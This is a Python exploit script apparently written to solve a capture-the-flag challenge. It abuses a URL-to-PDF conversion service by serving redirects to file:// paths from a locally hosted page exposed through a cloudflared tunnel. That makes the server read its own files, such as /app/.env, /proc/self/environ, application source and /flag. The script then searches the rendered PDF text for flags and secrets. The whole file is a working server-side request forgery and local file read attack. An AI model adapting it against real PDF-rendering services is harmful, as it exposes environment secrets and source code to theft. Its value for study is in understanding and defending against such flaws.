#!/usr/bin/env python3
import argparse
import http.server
import queue
import re
import shutil
import subprocess
import sys
import threading
import time
import urllib.parse
from pathlib import Path

import requests

BASE = "http://txg.chal2.teagod.tech:8722"

DEFAULT_PATHS = [
    "/app/index.js",
    "/app/server.js",
    "/app/app.js",
    "/app/src/index.js",
    "/app/src/server.js",
    "/app/src/app.js",
    "/app/package.json",
    "/app/.env",
    "/proc/self/environ",
    "/flag",
    "/flag.txt",
]

HIT_RE = re.compile(
    r"(NHNC\{[^}]+\}|teag\{[^}]+\}|ctf\{[^}]+\}|flag\{[^}]+\}|"
    r"flag|process\.env|require\(|express|puppeteer|playwright|readFile|/app/)",
    re.I,
)

class Handler(http.server.BaseHTTPRequestHandler):
    def log_message(self, fmt, *args):
        print("[http]", fmt % args)

    def send_html(self, html):
        data = html.encode()
        self.send_response(200)
        self.send_header("Content-Type", "text/html; charset=utf-8")
        self.send_header("Content-Length", str(len(data)))
        self.end_headers()
        self.wfile.write(data)

    def do_GET(self):
        u = urllib.parse.urlparse(self.path)
        qs = urllib.parse.parse_qs(u.query)
        to = qs.get("to", [""])[0]

        if u.path == "/ok":
            self.send_html("<h1>OK</h1><pre>tunnel works</pre>")
            return

        if u.path == "/redir":
            self.send_response(302)
            self.send_header("Location", to)
            self.end_headers()
            return

        if u.path == "/meta":
            self.send_html(f"""<!doctype html>
<html><head>
<meta http-equiv="refresh" content="0;url={to}">
</head><body><pre>meta refresh to {to}</pre></body></html>""")
            return

        if u.path == "/js":
            self.send_html(f"""<!doctype html>
<html><body>
<script>location.href = {to!r};</script>
<pre>js redirect to {to}</pre>
</body></html>""")
            return

        self.send_response(404)
        self.end_headers()

def start_http(port):
    srv = http.server.ThreadingHTTPServer(("127.0.0.1", port), Handler)
    threading.Thread(target=srv.serve_forever, daemon=True).start()
    print(f"[+] Local server on http://127.0.0.1:{port}")
    return srv

def start_cloudflared(port):
    if not shutil.which("cloudflared"):
        return None, None

    p = subprocess.Popen(
        ["cloudflared", "tunnel", "--url", f"http://127.0.0.1:{port}"],
        stdout=subprocess.PIPE,
        stderr=subprocess.STDOUT,
        text=True,
        errors="ignore",
    )

    q = queue.Queue()
    def reader():
        for line in p.stdout:
            print("[cloudflared]", line.rstrip())
            q.put(line)
    threading.Thread(target=reader, daemon=True).start()

    rgx = re.compile(r"https://[-a-zA-Z0-9]+\.trycloudflare\.com")
    deadline = time.time() + 45
    while time.time() < deadline:
        try:
            line = q.get(timeout=1)
        except queue.Empty:
            continue
        m = rgx.search(line)
        if m:
            return p, m.group(0)

    return p, None

def ask_token():
    print("\n[CAPTCHA] Solve captcha, rồi Console chạy:")
    print("""let t=document.querySelector('textarea[name="g-recaptcha-response"]').value; copy(t)""")
    t = input("TOKEN> ").strip()
    if not t or t.isdigit():
        print("[-] Token sai, đừng paste length.")
        sys.exit(1)
    return t

def pdf_to_text(path):
    if shutil.which("pdftotext"):
        try:
            return subprocess.check_output(
                ["pdftotext", str(path), "-"],
                stderr=subprocess.DEVNULL,
                timeout=15,
            ).decode("utf-8", "ignore")
        except Exception:
            pass

    try:
        from pypdf import PdfReader
        r = PdfReader(str(path))
        return "\n".join(page.extract_text() or "" for page in r.pages)
    except Exception:
        return ""

def convert(target, token, outbase):
    print("[+] Convert:", target)
    r = requests.post(
        BASE + "/convert",
        data={"url": target, "g-recaptcha-response": token},
        timeout=120,
    )
    print("[+] status =", r.status_code)
    print("[+] ctype  =", r.headers.get("content-type"))
    print("[+] len    =", len(r.content))

    if not r.content.startswith(b"%PDF"):
        Path(outbase + ".resp").write_bytes(r.content)
        print("[-] Non-PDF:")
        print(r.text[:1000])
        return False

    pdf = Path(outbase + ".pdf")
    txt = Path(outbase + ".txt")
    pdf.write_bytes(r.content)
    text = pdf_to_text(pdf)
    txt.write_text(text, encoding="utf-8", errors="ignore")

    print("[+] saved", pdf)
    print("[+] saved", txt)
    print("[+] preview:")
    print(text[:2500])

    for i, line in enumerate(text.splitlines()):
        if HIT_RE.search(line):
            lines = text.splitlines()
            lo = max(0, i - 6)
            hi = min(len(lines), i + 7)
            print("\n[!!!] HIT around line", i + 1)
            print("\n".join(lines[lo:hi]))
    return True

def normalize_public(u):
    u = u.strip().rstrip("/")
    parsed = urllib.parse.urlparse(u)
    if parsed.scheme and parsed.netloc:
        return f"{parsed.scheme}://{parsed.netloc}"
    return u

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=8000)
    ap.add_argument("--public-url")
    ap.add_argument("--mode", choices=["redir", "meta", "js", "ok"], default="redir")
    ap.add_argument("--path", default="/app/index.js")
    ap.add_argument("--token")
    args = ap.parse_args()

    srv = start_http(args.port)
    cf = None

    public = normalize_public(args.public_url) if args.public_url else None
    if not public:
        cf, public = start_cloudflared(args.port)

    if not public:
        print("[-] No public URL. Run cloudflared manually and pass --public-url.")
        return

    print("[+] Public:", public)

    if args.mode == "ok":
        target = public + "/ok"
        outbase = "ok"
    else:
        file_url = "file://" + args.path
        q = urllib.parse.quote(file_url, safe="")
        target = f"{public}/{args.mode}?to={q}"
        outbase = re.sub(r"[^a-zA-Z0-9_.-]+", "_", args.mode + "_" + args.path).strip("_")

    print("[+] Target URL:", target)

    # Test local public URL before burning captcha
    print("[+] Test public endpoint locally:")
    try:
        rr = requests.get(target if args.mode == "ok" else public + "/ok", timeout=10)
        print("    local status =", rr.status_code, "preview =", rr.text[:80].replace("\n", " "))
    except Exception as e:
        print("    local test failed:", e)

    token = args.token or ask_token()

    try:
        convert(target, token, outbase)
    finally:
        srv.shutdown()
        if cf:
            cf.terminate()

if __name__ == "__main__":
    main()